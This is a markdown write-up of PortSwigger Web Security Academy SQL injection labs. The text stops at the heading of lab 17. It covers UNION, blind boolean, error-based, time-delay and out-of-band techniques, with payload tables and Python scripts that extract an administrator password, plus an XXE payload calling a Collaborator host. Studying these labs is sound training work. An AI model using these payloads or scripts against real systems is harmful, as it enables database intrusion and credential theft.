# SQL Injection — PortSwigger Web Security Academy

![sql-injection](images/overview/sql-injection.png)

﷽

## Concept

SQL injection (SQLi) is a vulnerability that occurs when an application places user input directly into a SQL query. Because the input becomes part of the query, an attacker can change what the query does — for example, bypass a filter, read data from other tables, or, in serious cases, modify or delete database data.

- **What it is / detection:** SQLi = user input concatenated into a query instead of bound as data. Probe with `'` (syntax error), `--` (comment out the rest), and `1=0` vs `1=1` (result flips).
- **UNION-based (visible):** append `UNION SELECT` to pull another table's rows into the page. Recon first: column count with `ORDER BY n`, then which column displays text.
- **Blind — conditional responses:** no data returned; a true/false condition changes page content (e.g. "Welcome back" appears/disappears) — boolean oracle; extract length, then characters.
- **Blind — conditional errors:** page content is identical either way, but a forced error (`1/0`) makes true → `500`, false → `200` — status-code oracle.
- **Visible error-based:** the error message itself echoes the value (`CAST(... AS int)` fails and prints it) — data leaks in error text, not just status code.
- **Blind — time delays:** content and status code are identical; a true condition triggers `pg_sleep`, false does not — elapsed-time oracle.
- **Blind — out-of-band:** no visible difference at all; the payload forces a DNS/HTTP lookup to an attacker server (Burp Collaborator).
- **Prevention:** parameterized queries / prepared statements everywhere; least-privilege DB account. Input filtering alone is not protection.

---

<details>
<summary>1. SQL injection vulnerability in WHERE clause allowing retrieval of hidden data</summary>

**What I did:**

1. Open the lab and intercept `GET /filter?category=Lifestyle`, send to Repeater.
2. `category=Lifestyle'` → `500 Internal Server Error`.
3. `category=Lifestyle'--` → `200 OK` (`--` comments out `AND released = 1`).
4. `category=Lifestyle'+OR+1=0--` → `200 OK`, only Lifestyle products.
5. `category=Lifestyle'+OR+1=1--` → `200 OK`, all products.

**Why it worked:** input broke out of the string literal and became SQL logic; commenting out the `released` filter exposed hidden rows.

**Payloads:**

| Step | Input | Output |
|------|-------|--------|
| 1 | `category=Lifestyle'` | `500 Internal Server Error` |
| 2 | `category=Lifestyle'--` | `200 OK` |
| 3 | `category=Lifestyle'+OR+1=0--` | `200 OK`, only Lifestyle products |
| 4 | `category=Lifestyle'+OR+1=1--` | `200 OK`, all products |

**Screenshots:**

![Open lab](images/01-retrieving-hidden-data/access.png)

![Intercept category parameter](images/01-retrieving-hidden-data/parameter-Lifestyles.png)

![Single quote causes 500 error](images/01-retrieving-hidden-data/01-error-single-quote.png)

![Comment out rest of query](images/01-retrieving-hidden-data/02-comment-out-rest.png)

![False condition OR 1=0](images/01-retrieving-hidden-data/03-or-1-0-false-condition.png)

![True condition OR 1=1 returns all products](images/01-retrieving-hidden-data/04-or-1-1-all-products.png)

![Lab solved](images/01-retrieving-hidden-data/05-solved.png)

</details>

---

<details>
<summary>2. SQL injection vulnerability allowing login bypass</summary>

**What I did:**

1. Intercept the login request and send it to Repeater.
2. `username=administrator'` → `500` error.
3. Forward with `username=administrator'--` — `--` comments out the password check.
4. Logged in as `administrator`.

**Why it worked:** `--` commented out the password check, so matching only the username was enough to authenticate.

**Payloads:**

| Step | Input | Output |
|------|-------|--------|
| 1 | `username=administrator'` | `500` error |
| 2 | `username=administrator'--` | Logged in as `administrator` |

**Screenshots:**

![Open lab](images/02-login-bypass/access.png)

![My account page](images/02-login-bypass/go-my-account-and-login.png)

![Send login to Repeater](images/02-login-bypass/repeater.png)

![administrator' causes 500](images/02-login-bypass/error.png)

![Forward administrator'--](images/02-login-bypass/forward.png)

![Logged in as administrator](images/02-login-bypass/my-account-get-login-administrator.png)

</details>

---

<details>
<summary>3. SQL injection attack, querying the database type and version on Oracle</summary>

**What I did:**

1. Intercept the request and send it to Repeater.
2. Confirm injection with `'` and `--`.
3. Use Oracle-specific version queries such as `SELECT banner FROM v$version` or `SELECT version FROM v$instance`.
4. Retrieve the database version string through the UNION or error-based channel.

**Why it worked:** Oracle stores version metadata in dynamic performance views (`v$version`, `v$instance`), which can be queried through an injection point to fingerprint the database.

**Payloads:**

| Step | Input | Output |
|------|-------|--------|
| 1 | `'` / `--` | Confirm injection point |
| 2 | `SELECT banner FROM v$version` | Oracle version string |
| 3 | `SELECT version FROM v$instance` | Oracle instance version |

**Screenshots:**

None yet — screenshots need to be captured in `images/03-db-version-oracle/`.

</details>

---

<details>
<summary>4. SQL injection attack, querying the database type and version on MySQL and Microsoft</summary>

**What I did:**

1. Send `category=Gifts` to Repeater.
2. `category=Gifts'--+` → `200`; `ORDER BY 3--+` → error (two columns).
3. `UNION SELECT NULL,NULL--+` → `200`.
4. `UNION SELECT @@version,'VULN'--+` → version string displayed.

**Why it worked:** version functions are just expressions — returning one through the text column fingerprints the DBMS for later payloads.

**Payloads:**

| Step | Input | Output |
|------|-------|--------|
| 1 | `category=Gifts'--+` | `200 OK` |
| 2 | `category=Gifts' ORDER BY 3--+` | Error (two columns) |
| 3 | `category=' UNION SELECT NULL,NULL--+` | `200 OK` |
| 4 | `category=' UNION SELECT @@version,'VULN'--+` | Version string displayed |

**Screenshots:**

![Not solved](images/04-db-version-mysql-microsoft/open.png)

![Shop — Gifts category](images/04-db-version-mysql-microsoft/gift-parameter.png)

![HTTP history to Repeater](images/04-db-version-mysql-microsoft/http-history-to-repeater.png)

![Single quote error](images/04-db-version-mysql-microsoft/error.png)

![Comment error](images/04-db-version-mysql-microsoft/error-comment.png)

![Comment --+ works](images/04-db-version-mysql-microsoft/success-comment.png)

![ORDER BY 1](images/04-db-version-mysql-microsoft/order-by-1.png)

![ORDER BY 2](images/04-db-version-mysql-microsoft/order-by-2.png)

![ORDER BY 3 error](images/04-db-version-mysql-microsoft/error-order-by-3.png)

![UNION SELECT NULL,NULL](images/04-db-version-mysql-microsoft/give-union-select-null-null.png)

![UNION 'VULN','VULN'](images/04-db-version-mysql-microsoft/input-string-vuln.png)

![Cheat sheet — database version queries](images/04-db-version-mysql-microsoft/cheatsheet.png)

![UNION SELECT @@version](images/04-db-version-mysql-microsoft/check-version.png)

</details>

---

<details>
<summary>5. SQL injection attack, listing the database contents on non-Oracle databases</summary>

**What I did:**

1. Send `category=Gifts` to Repeater; `ORDER BY 3--` → error (two columns).
2. `UNION SELECT table_name,NULL FROM information_schema.tables--` → finds `users_zywkdp`.
3. Column names are `username_ulybzn` and `password_vvuamg`.
4. `UNION SELECT username_ulybzn,password_vvuamg FROM users_zywkdp--`.
5. Log in as `administrator`.

**Why it worked:** `information_schema` is standard catalog metadata — it tells me the real (randomized) names instead of guessing `users`.

**Payloads:**

| Step | Input | Output |
|------|-------|--------|
| 1 | `category=Gifts' ORDER BY 3--` | Error |
| 2 | `category=' UNION SELECT table_name,NULL FROM information_schema.tables--` | Finds `users_zywkdp` |
| 3 | `category=' UNION SELECT column_name,NULL FROM information_schema.columns WHERE table_name='users_zywkdp'--` | `username_ulybzn`, `password_vvuamg` |
| 4 | `category=' UNION SELECT username_ulybzn,password_vvuamg FROM users_zywkdp--` | Credentials leaked |
| 5 | Login as `administrator` | Access granted |

**Screenshots:**

![Not solved](images/05-db-contents-non-oracle/open.png)

![Shop — Gifts with proxy](images/05-db-contents-non-oracle/params-gift-active-proxy.png)

![Send to Repeater](images/05-db-contents-non-oracle/send-repeater.png)

![Single quote error](images/05-db-contents-non-oracle/test-error.png)

![Comment --](images/05-db-contents-non-oracle/test-comment.png)

![ORDER BY 1](images/05-db-contents-non-oracle/test-order-by-1.png)

![ORDER BY 2](images/05-db-contents-non-oracle/test-order-by-2.png)

![ORDER BY 3 error](images/05-db-contents-non-oracle/error-order-by-3.png)

![UNION NULL,NULL](images/05-db-contents-non-oracle/test-union-null.png)

![UNION 'A','B'](images/05-db-contents-non-oracle/test-union-string.png)

![List information_schema.tables](images/05-db-contents-non-oracle/test-listing-tables.png)

![Find users table](images/05-db-contents-non-oracle/find-users-tables.png)

![Get credential columns](images/05-db-contents-non-oracle/success-get-credential-columns.png)

![Administrator credentials leaked](images/05-db-contents-non-oracle/success-get-credential-administrator.png)

![Verify credentials](images/05-db-contents-non-oracle/verify-credentials.png)

![Lab solved](images/05-db-contents-non-oracle/success-login-credentials.png)

</details>

---

<details>
<summary>6. SQL injection attack, listing the database contents on Oracle</summary>

**What I did:**

1. Intercept the request and send it to Repeater.
2. Confirm injection with `'` and `--`.
3. Query `ALL_TABLES` or `DBA_TABLES` to enumerate tables.
4. Query `ALL_TAB_COLUMNS` to enumerate columns.
5. Extract data from the target table through UNION or blind channel.

**Why it worked:** Oracle exposes metadata through `ALL_TABLES`, `ALL_TAB_COLUMNS`, and `ALL_USERS`, which can be queried via SQL injection to enumerate and extract database contents.

**Payloads:**

| Step | Input | Output |
|------|-------|--------|
| 1 | `'` / `--` | Confirm injection point |
| 2 | `SELECT table_name FROM all_tables WHERE rownum=1--` | Table names |
| 3 | `SELECT column_name FROM all_tab_columns WHERE table_name='USERS'--` | Column names |
| 4 | `SELECT username,password FROM users--` | Credentials |

**Screenshots:**

None yet — screenshots need to be captured in `images/06-db-contents-oracle/`.

</details>

---

<details>
<summary>7. SQL injection UNION attack, determining the number of columns returned by the query</summary>

**What I did:**

1. Send `category=Pets` to Repeater.
2. `category='` → error; `category='--` → `200`.
3. Column count: `ORDER BY 1/2/3` → `200`, `ORDER BY 4` → `500` (three columns).
4. `category=' UNION SELECT 1,2,3--` → `500`.
5. `category=' UNION SELECT NULL,NULL,NULL--` → `200`.

**Why it worked:** `ORDER BY` past the last column errors; `NULL` placeholders count columns without type errors.

**Payloads:**

| Step | Input | Output |
|------|-------|--------|
| 1 | `category='` | Error |
| 2 | `category='--` | `200 OK` |
| 3 | `category=' ORDER BY 1--` | `200 OK` |
| 4 | `category=' ORDER BY 2--` | `200 OK` |
| 5 | `category=' ORDER BY 3--` | `200 OK` |
| 6 | `category=' ORDER BY 4--` | `500 Error` |
| 7 | `category=' UNION SELECT NULL,NULL,NULL--` | `200 OK` |

**Screenshots:**

![Not solved](images/07-union-column-count/access.png)

![Shop — Pets category search](images/07-union-column-count/go-to-search-parameter-Pets.png)

![Intercept Pets request](images/07-union-column-count/intercept.png)

![Single quote error](images/07-union-column-count/error.png)

![Comment with --](images/07-union-column-count/comments.png)

![ORDER BY 1 (200)](images/07-union-column-count/ORDER-BY-1.png)

![ORDER BY 2 (200)](images/07-union-column-count/ORDER-BY-2.png)

![ORDER BY 3 (200)](images/07-union-column-count/ORDER-BY-3.png)

![ORDER BY 4 (error)](images/07-union-column-count/Error-in-ORDER-BY-4.png)

![Three columns confirmed](images/07-union-column-count/ORDER-BY-give-a-detected-select-table-in-3.png)

![UNION SELECT with +NULL](images/07-union-column-count/add-+-repersentation.png)

![UNION SELECT NULL,NULL,NULL](images/07-union-column-count/change-NULL.png)

![UNION accepted (200)](images/07-union-column-count/success.png)

</details>

---

<details>
<summary>8. SQL injection UNION attack, finding a column containing text</summary>

**What I did:**

1. Send `category=Gifts` to Repeater.
2. `category=Gifts'--` → `200`.
3. `ORDER BY 4` → error (three columns).
4. `UNION SELECT NULL,'AAAA',NULL--` → `'AAAA'` reflected.

**Why it worked:** only a text column can display arbitrary strings, so it is the column to aim stolen data at.

**Payloads:**

| Step | Input | Output |
|------|-------|--------|
| 1 | `category=Gifts'--` | `200 OK` |
| 2 | `category=' ORDER BY 4--` | Error (three columns) |
| 3 | `category=' UNION SELECT NULL,'AAAA',NULL--` | `'AAAA'` reflected |

**Screenshots:**

![Not solved](images/08-union-text-column/access.png)

![Shop — Gifts category](images/08-union-text-column/Open-Gifts-parameter.png)

![Intercept and Repeater](images/08-union-text-column/intercept-and-repeater.png)

![Single quote error](images/08-union-text-column/error.png)

![Comment with --](images/08-union-text-column/comments.png)

![ORDER BY 1](images/08-union-text-column/ORDER-BY-1.png)

![ORDER BY 2](images/08-union-text-column/ORDER-BY-2.png)

![ORDER BY 3](images/08-union-text-column/ORDER-BY-3.png)

![ORDER BY 4 error](images/08-union-text-column/Error-in-ORDER-BY-4.png)

![UNION SELECT NULL,NULL,NULL](images/08-union-text-column/change-NULL.png)

!['AAAA' reflected](images/08-union-text-column/response-success.png)

</details>

---

<details>
<summary>9. SQL injection UNION attack, retrieving data from other tables</summary>

**What I did:**

1. Send `category=Gifts` to Repeater.
2. `category=Gifts'--` → `200`; `ORDER BY 3` → error (two columns).
3. `UNION SELECT NULL,NULL--` and `...UNION SELECT 'A','B'--` → `200`.
4. `UNION SELECT username,password from users--` → leaks credentials.
5. Log in as `administrator`.

**Why it worked:** UNION appends rows from any table I name, in the column types the original query expects.

**Payloads:**

| Step | Input | Output |
|------|-------|--------|
| 1 | `category=Gifts'--` | `200 OK` |
| 2 | `category=' ORDER BY 3--` | Error (two columns) |
| 3 | `category=' UNION SELECT NULL,NULL--` | `200 OK` |
| 4 | `category=' UNION SELECT 'A','B'--` | `200 OK` |
| 5 | `category=' UNION SELECT username,password FROM users--` | Credentials leaked |
| 6 | Login as `administrator` | Access granted |

**Screenshots:**

![Not solved](images/09-union-retrieve-data/access.png)

![Shop — Gifts category](images/09-union-retrieve-data/Open-Gifts-parameter.png)

![Intercept and Repeater](images/09-union-retrieve-data/intercept-and-repeater.png)

![Single quote error](images/09-union-retrieve-data/error.png)

![Comment with --](images/09-union-retrieve-data/comments.png)

![ORDER BY 1](images/09-union-retrieve-data/ORDER-BY-1.png)

![ORDER BY 2](images/09-union-retrieve-data/ORDER-BY-2.png)

![ORDER BY 3 error](images/09-union-retrieve-data/error-in-ORDER-BY-3.png)

![UNION SELECT NULL,NULL](images/09-union-retrieve-data/change-NULL.png)

![UNION SELECT 'a','b'](images/09-union-retrieve-data/change-tables-input-string.png)

![UNION SELECT username,password](images/09-union-retrieve-data/statments-username-password.png)

![Open response](images/09-union-retrieve-data/open-respone.png)

![Copy response URL](images/09-union-retrieve-data/copy-paste-url.png)

![Leaked username,password](images/09-union-retrieve-data/leak.png)

![Login — administrator](images/09-union-retrieve-data/login.png)

![Lab solved](images/09-union-retrieve-data/success-login.png)

</details>

---

<details>
<summary>10. SQL injection UNION attack, retrieving multiple values in a single column</summary>

**What I did:**

1. Send `category=Pets` to Repeater.
2. `ORDER BY 3` → error (two columns).
3. `UNION SELECT NULL,'B'--` → `200` (second column holds text).
4. `UNION SELECT NULL,username||password from users--` → `200`.
5. Add separator: `UNION SELECT NULL,username||'_'||password from users--`.
6. Log in as `administrator`.

**Why it worked:** string concatenation (`||`) packs several values into the one text column the page displays.

**Payloads:**

| Step | Input | Output |
|------|-------|--------|
| 1 | `category=' ORDER BY 3--` | Error (two columns) |
| 2 | `category=' UNION SELECT NULL,'B'--` | `200 OK` |
| 3 | `category=' UNION SELECT NULL,username||password FROM users--` | `200 OK` |
| 4 | `category=' UNION SELECT NULL,username||'_'||password FROM users--` | Concatenated values |
| 5 | Login as `administrator` | Access granted |

**Screenshots:**

![Not solved](images/10-union-multiple-values/access.png)

![Shop — Pets category](images/10-union-multiple-values/Open-Pets-parameter.png)

![Intercept and Repeater](images/10-union-multiple-values/intercept-and-repeater.png)

![Single quote error](images/10-union-multiple-values/error.png)

![Comment with --](images/10-union-multiple-values/comments.png)

![ORDER BY 1](images/10-union-multiple-values/ORDER-BY-1.png)

![ORDER BY 2](images/10-union-multiple-values/ORDER-BY-2.png)

![ORDER BY 3 error](images/10-union-multiple-values/error-in-ORDER-BY-3.png)

![UNION 'A','B' error](images/10-union-multiple-values/error-change-tables-input-string.png)

![UNION NULL,NULL](images/10-union-multiple-values/success-change-tables-input-null.png)

![UNION NULL,'B'](images/10-union-multiple-values/success-change-tables-input-string-b.png)

![String concatenation reference](images/10-union-multiple-values/portswigger-string-concatenation-reference.png)

![SQL concatenation syntax](images/10-union-multiple-values/opsgrep-string-concatenation-references.png)

![UNION username,password error](images/10-union-multiple-values/union-select-statments-error.png)

![Single | error](images/10-union-multiple-values/error-input-|-string-concatenation.png)

![|| concatenation works](images/10-union-multiple-values/success-spawn-users-password-input-||-string-concatenation.png)

![||| error](images/10-union-multiple-values/error-input-|||-string-concatenation.png)

![|||| error](images/10-union-multiple-values/error-input-||||-string-concatenation.png)

![||''|| works](images/10-union-multiple-values/success-spawn-users-password-input-||''||-string-concatenation.png)

![||'_'|| separator](images/10-union-multiple-values/success-spawn-users-password-input-||'_'||-string-concatenation.png)

![||'+'|| separator](images/10-union-multiple-values/success-spawn-users-password-input-||'+'||-string-concatenation.png)

![||'~'|| separator](images/10-union-multiple-values/success-spawn-users-password-input-||'~'||-string-concatenation.png)

![Login — administrator](images/10-union-multiple-values/login.png)

![Lab solved](images/10-union-multiple-values/success-login.png)

</details>

---

<details>
<summary>11. Blind SQL injection with conditional responses</summary>

**What I did:**

1. Send a request with the `TrackingId` cookie to Repeater.
2. `TrackingId=...'` → "Welcome back" disappears.
3. `TrackingId=...'--+` → message returns.
4. `...AND (SELECT 'a' FROM users LIMIT 1)='a'--+` → confirms `users`.
5. Length: `...WHERE username='administrator' AND LENGTH(password)>19)='a'--+` (true), `>20` (false) → length 20.
6. Chars: `...AND (SELECT SUBSTRING(password,1,1)='a' FROM users WHERE username='administrator')='a'--+`.
7. Log in as `administrator`.

**Why it worked:** the "Welcome back" message is a boolean oracle — true conditions keep it, false ones remove it, so data leaks one bit at a time.

**Code — Python (`blind-sql-injection-conditional-responses.py`):**

```python
import requests
import string

url = "https://0a10003803f349cf80be26a5007c00d1.web-security-academy.net/login"

tracking_id = "7Itm5DEgpF70MXu9"
session = "3mQEAdAHV0kDtdwEARtu43bCdwniet64"

chars = string.ascii_lowercase + string.digits
password = ""

for position in range(1, 31):
    for char in chars:
        cookies = {
            "TrackingId": f"{tracking_id}' AND (SELECT SUBSTRING(password,{position},1) FROM users WHERE username='administrator')='{char}'--",
            "session": session
        }

        response = requests.get(url, cookies=cookies)

        if "Welcome back!" in response.text:
            password += char
            print(f"[+] {position}: {char} -> {password}")
            break

print(f"\nPassword: {password}")
```

**Payloads:**

| Step | Input | Output |
|------|-------|--------|
| 1 | `TrackingId=...'` | "Welcome back" disappears |
| 2 | `TrackingId=...'--+` | Message returns |
| 3 | `TrackingId=...AND (SELECT 'a' FROM users LIMIT 1)='a'--+` | Confirms `users` table |
| 4 | `TrackingId=...LENGTH(password)>19--+` | True → length 20 |
| 5 | `TrackingId=...SUBSTRING(password,1,1)='a'--+` | Character extraction |

**Screenshots:**

![Not solved](images/11-blind-conditional-responses/open.png)

![Login page](images/11-blind-conditional-responses/go-my-login.png)

![Send TrackingId to Repeater](images/11-blind-conditional-responses/send-repeater.png)

![Normal TrackingId request](images/11-blind-conditional-responses/test-request-normal.png)

![Single quote hides Welcome back](images/11-blind-conditional-responses/test-single-quote-welcome-back.png)

![--+ restores Welcome back](images/11-blind-conditional-responses/test-comment.png)

![Verify users table](images/11-blind-conditional-responses/verify-users-table.png)

![LENGTH(password)>1](images/11-blind-conditional-responses/test-length-gt-1.png)

![LENGTH(password)>15](images/11-blind-conditional-responses/test-length-gt-15.png)

![LENGTH(password)>20 (false)](images/11-blind-conditional-responses/test-length-gt-20.png)

![LENGTH(password)>19](images/11-blind-conditional-responses/test-length-gt-19.png)

![SUBSTRING character extraction](images/11-blind-conditional-responses/test-substring-progress.png)

![Python script](images/11-blind-conditional-responses/python-script.png)

![Running extraction script](images/11-blind-conditional-responses/run-python-script.png)

![Login — administrator](images/11-blind-conditional-responses/login-administrator.png)

![Lab solved](images/11-blind-conditional-responses/solved.png)

</details>

---

<details>
<summary>12. Blind SQL injection with conditional errors</summary>

**What I did:**

1. Send the `TrackingId` request to Repeater.
2. Conditional error (Oracle): `TrackingId=...' AND (SELECT CASE WHEN (1=1) THEN TO_CHAR(1/0) ELSE 'a' END FROM dual)='a'--` → `500`; `(1=2)` → `200`.
3. Length: `...CASE WHEN LENGTH(password)>1 THEN TO_CHAR(1/0) ELSE 'a' END ...='a'--`.
4. Chars: `...CASE WHEN SUBSTR(password,1,1)='a' THEN TO_CHAR(1/0) ELSE 'a' END ...='a'--`.
5. Log in as `administrator`.

**Why it worked:** when the page hides all content differences, a deliberate division-by-zero still turns the boolean answer into a visible status-code difference.

**Code — Python (`blind-sql-injection-conditional-errors-to-check-length-password.py`) — password length:**

```python
import requests

url = "https://0aef008f04667a9c83ee831e004800e8.web-security-academy.net/"

tracking_id = "cf0TIM6uE9oXtwj5"
session = "CN3T8AJ1GDQhTbXSNaVdhu020gESmoic"

for length in range(1, 31):
    cookies = {
        "TrackingId": f"{tracking_id}' AND (SELECT CASE WHEN LENGTH(password) > {length} THEN TO_CHAR(1/0) ELSE 'a' END FROM users WHERE username='administrator')='a'--",
        "session": session
    }

    response = requests.get(url, cookies=cookies)

    if response.status_code == 500:
        print(f"[+] Length > {length}: TRUE")
    else:
        print(f"[+] Password length: {length}")
        break
```

**Code — Python (`blind-sql-injection-conditional-errors.py`) — character extraction:**

```python
import requests
import string

url = "https://0aef008f04667a9c83ee831e004800e8.web-security-academy.net/"

tracking_id = "cf0TIM6uE9oXtwj5"
session = "CN3T8AJ1GDQhTbXSNaVdhu020gESmoic"

chars = string.ascii_letters + string.digits
password = ""

for position in range(1, 21):
    for char in chars:
        cookies = {
            "TrackingId": f"{tracking_id}' AND (SELECT CASE WHEN SUBSTR(password,{position},1)='{char}' THEN TO_CHAR(1/0) ELSE 'a' END FROM users WHERE username='administrator')='a'--",
            "session": session
        }

        response = requests.get(url, cookies=cookies)

        if response.status_code == 500:
            password += char
            print(f"[+] {position}: {char} -> {password}")
            break

print(f"\nPassword: {password}")
```

**Payloads:**

| Step | Input | Output |
|------|-------|--------|
| 1 | `TrackingId=...CASE WHEN (1=1) THEN TO_CHAR(1/0) ELSE 'a' END...='a'--` | `500` (true) |
| 2 | `TrackingId=...CASE WHEN (1=2) THEN TO_CHAR(1/0) ELSE 'a' END...='a'--` | `200` (false) |
| 3 | `TrackingId=...LENGTH(password)>1...` | Status-code oracle for length |
| 4 | `TrackingId=...SUBSTR(password,1,1)='a'...` | Status-code oracle for chars |

**Screenshots:**

![Not solved](images/12-blind-conditional-errors/01-access.png)

![Open the lab page](images/12-blind-conditional-errors/02-open-pages.png)

![Activate Burp proxy](images/12-blind-conditional-errors/03-activate-proxy.png)

![Send request to Repeater](images/12-blind-conditional-errors/04-send-request-to-repeater.png)

![Single quote](images/12-blind-conditional-errors/05-test-single-quote.png)

![SQL comment --](images/12-blind-conditional-errors/06-test-sql-comment.png)

![True condition (500)](images/12-blind-conditional-errors/07-test-true-condition.png)

![False condition (200)](images/12-blind-conditional-errors/08-test-false-condition.png)

![LENGTH(password)>1](images/12-blind-conditional-errors/09-password-length-greater-than-1.png)

![LENGTH(password)>100](images/12-blind-conditional-errors/10-password-length-greater-than-100.png)

![Password length result](images/12-blind-conditional-errors/11-password-length-result.png)

![Password length enumeration script](images/12-blind-conditional-errors/12-password-length-enumeration-script.png)

![SUBSTR character test](images/12-blind-conditional-errors/13-test-substring-password.png)

![Character enumeration script](images/12-blind-conditional-errors/14-password-character-enumeration-script.png)

![Administrator password extracted](images/12-blind-conditional-errors/15-administrator-password-extracted.png)

![Login — administrator](images/12-blind-conditional-errors/16-administrator-login.png)

![Lab solved](images/12-blind-conditional-errors/17-login-success.png)

</details>

---

<details>
<summary>13. Visible error-based SQL injection</summary>

**What I did:**

1. Send the `TrackingId` request to Repeater.
2. `TrackingId=...'` and `TrackingId=...--` to confirm.
3. `TrackingId=... ' AND CAST((SELECT 1) AS int)--`.
4. Username: `... ' AND 1=CAST((SELECT username FROM users) AS int)--`.
5. Password: `... ' AND 1=CAST((SELECT password FROM users LIMIT 1) AS int)--`.
6. Log in as `administrator`.

**Why it worked:** invalid CAST makes the DBMS echo the value it failed to convert — the error message itself becomes the exfiltration channel.

**Payloads:**

| Step | Input | Output |
|------|-------|--------|
| 1 | `TrackingId=...'` | Error |
| 2 | `TrackingId=...--` | Confirmed |
| 3 | `TrackingId=... AND CAST((SELECT 1) AS int)--` | Error-based test |
| 4 | `TrackingId=... AND 1=CAST((SELECT username FROM users) AS int)--` | Username in error |
| 5 | `TrackingId=... AND 1=CAST((SELECT password FROM users LIMIT 1) AS int)--` | Password in error |

**Screenshots:**

![Not solved](images/13-visible-error-based/01-access.png)

![Send TrackingId to Repeater](images/13-visible-error-based/02-send-to-repeater.png)

![Single quote](images/13-visible-error-based/03-single-quote.png)

![SQL comment --](images/13-visible-error-based/04-sql-comments.png)

![CAST integer (false)](images/13-visible-error-based/05-cast-integer-false.png)

![CAST integer (true)](images/13-visible-error-based/06-cast-integer-true.png)

![Clear cookie and retry](images/13-visible-error-based/10-clear-cookie-retry.png)

![Extract username](images/13-visible-error-based/07-extract-username.png)

![LIMIT 1 username](images/13-visible-error-based/08-limit-one-username.png)

![Extract password](images/13-visible-error-based/09-extract-password.png)

![Login — administrator](images/13-visible-error-based/11-administrator-login.png)

![Lab solved](images/13-visible-error-based/12-solved.png)

</details>

---

<details>
<summary>14. Blind SQL injection with time delays</summary>

**What I did:**

1. Send the `TrackingId` request to Repeater.
2. Delay: `TrackingId=...'||(SELECT pg_sleep(10))||'` → ~10 s.

**Why it worked:** when neither content nor status codes change, response time still encodes the boolean answer.

**Payloads:**

| Step | Input | Output |
|------|-------|--------|
| 1 | `TrackingId=...'||(SELECT pg_sleep(10))||'--` | ~10 second delay |

**Screenshots:**

![Not solved](images/14-blind-time-delays/access.png)

![Capture request to Repeater](images/14-blind-time-delays/capture-request-repeater.png)

![pg_sleep(10) time delay](images/14-blind-time-delays/test-pg-sleep-time-delay.png)

</details>

---

<details>
<summary>15. Blind SQL injection with time delays and information retrieval</summary>

**What I did:**

1. Send the `TrackingId` request to Repeater.
2. Delay: `TrackingId=...'||(SELECT pg_sleep(10))||'` → ~10 s.
3. Conditional: `TrackingId=...'||CASE WHEN (1=1) THEN pg_sleep(10) ELSE pg_sleep(0) END--`.
4. Table/user: `...||(SELECT CASE WHEN (1=1) THEN pg_sleep(10) ELSE pg_sleep(0) END FROM users)--`, then add `WHERE username='administrator'`.
5. Length: `...WHEN LENGTH(password)=20 THEN pg_sleep(10)...`.
6. Chars: `...WHEN SUBSTRING(password,1,1)='a' THEN pg_sleep(10)...`.
7. Log in as `administrator`.

**Why it worked:** when neither content nor status codes change, response time still encodes the boolean answer.

**Code — Python (`blind-sql-injection-time-delays-retrieval-information.py`):**

```python
import requests
import string
import time

url = "https://0a7800c3041616da80c6216900aa0033.web-security-academy.net/"
tracking_id = "UUHgnp4idxP5HXuZ"
session = "lxguDCkoOTdbg9IixxExVJvwgCUFEWhH"

delay, threshold, max_length = 10, 9.5, 50
chars = string.ascii_lowercase + string.digits

http = requests.Session()
http.headers["User-Agent"] = "Mozilla/5.0"

password = ""

print("[*] Time-Based Blind SQLi")
print("[*] Extracting administrator password...\n")

for pos in range(1, max_length + 1):
    for char in chars:
        cookies = {
            "TrackingId": (
                f"{tracking_id}'||(SELECT CASE WHEN "
                f"SUBSTRING(password,{pos},1)='{char}' "
                f"THEN pg_sleep({delay}) ELSE pg_sleep(0) END "
                "FROM users WHERE username='administrator')--"
            ),
            "session": session
        }

        try:
            start = time.perf_counter()
            http.get(url, cookies=cookies, timeout=delay + 10)
            elapsed = time.perf_counter() - start

            if elapsed >= threshold:
                password += char
                print(f"[+] {pos:02}: {char} | {elapsed * 1000:.2f} ms")
                break

        except requests.RequestException:
            continue
    else:
        print(f"\n[!] Extraction stopped at position {pos}.")
        break

print(f"\n[+] Password: {password}")
```

**Payloads:**

| Step | Input | Output |
|------|-------|--------|
| 1 | `TrackingId=...'||(SELECT pg_sleep(10))||'--` | ~10 s delay |
| 2 | `TrackingId=...'||CASE WHEN (1=1) THEN pg_sleep(10) ELSE pg_sleep(0) END--` | Delayed if true |
| 3 | `TrackingId=...LENGTH(password)=20 THEN pg_sleep(10)...` | Length oracle |
| 4 | `TrackingId=...SUBSTRING(password,1,1)='a' THEN pg_sleep(10)...` | Character oracle |

**Screenshots:**

![Not solved](images/15-blind-time-delays-info-retrieval/access.png)

![Capture request to Repeater](images/15-blind-time-delays-info-retrieval/capture-request-repeater.png)

![pg_sleep(10) time delay](images/15-blind-time-delays-info-retrieval/test-pg-sleep-time-delay.png)

![False condition (fast)](images/15-blind-time-delays-info-retrieval/test-false-condition.png)

![True condition (delayed)](images/15-blind-time-delays-info-retrieval/test-true-condition.png)

![Verify users table](images/15-blind-time-delays-info-retrieval/identify-users-table.png)

![Verify zeroday username](images/15-blind-time-delays-info-retrieval/verify-zeroday-username.png)

![Verify administrator username](images/15-blind-time-delays-info-retrieval/verify-administrator-username.png)

![Password length = 1](images/15-blind-time-delays-info-retrieval/test-password-length-1.png)

![Password length = 10](images/15-blind-time-delays-info-retrieval/test-password-length-10.png)

![Confirm password length 20](images/15-blind-time-delays-info-retrieval/confirm-password-length-20.png)

![SUBSTRING character test](images/15-blind-time-delays-info-retrieval/test-password-character.png)

![Time-based extraction](images/15-blind-time-delays-info-retrieval/extract-password-python.png)

![Login — administrator](images/15-blind-time-delays-info-retrieval/administrator-login-page.png)

![Lab completed](images/15-blind-time-delays-info-retrieval/completed.png)

</details>

---

<details>
<summary>16. Blind SQL injection with out-of-band interaction</summary>

**What I did:**

This lab requires Burp Collaborator (Burp Suite Professional). The payload forces a DNS/HTTP lookup to an attacker-controlled server, confirming blind SQL injection without any visible response difference.

**Why it worked:** no visible difference at all; the payload forces a DNS/HTTP lookup to an attacker server (Burp Collaborator).

**Payloads:**

| Step | Input | Output |
|------|-------|--------|
| 1 | `TrackingId=...||(SELECT extractvalue(xmltype('<?xml version="1.0" encoding="UTF-8"?><!DOCTYPE root [ <!ENTITY % remote SYSTEM "http://BURP_COLLABORATOR_SUBDOMAIN.burpcollaborator.net/"> ]><root>&remote;</root>'),'/l') FROM dual)||'` | DNS/HTTP lookup to Collaborator |

**Screenshots:**

None yet — requires Burp Collaborator. Screenshots go in `images/16-blind-out-of-band-interaction/`.

</details>

---

<details>
<summary>17. Blind SQL injection with out-of-band data exfiltration</summary>

**What I did:**

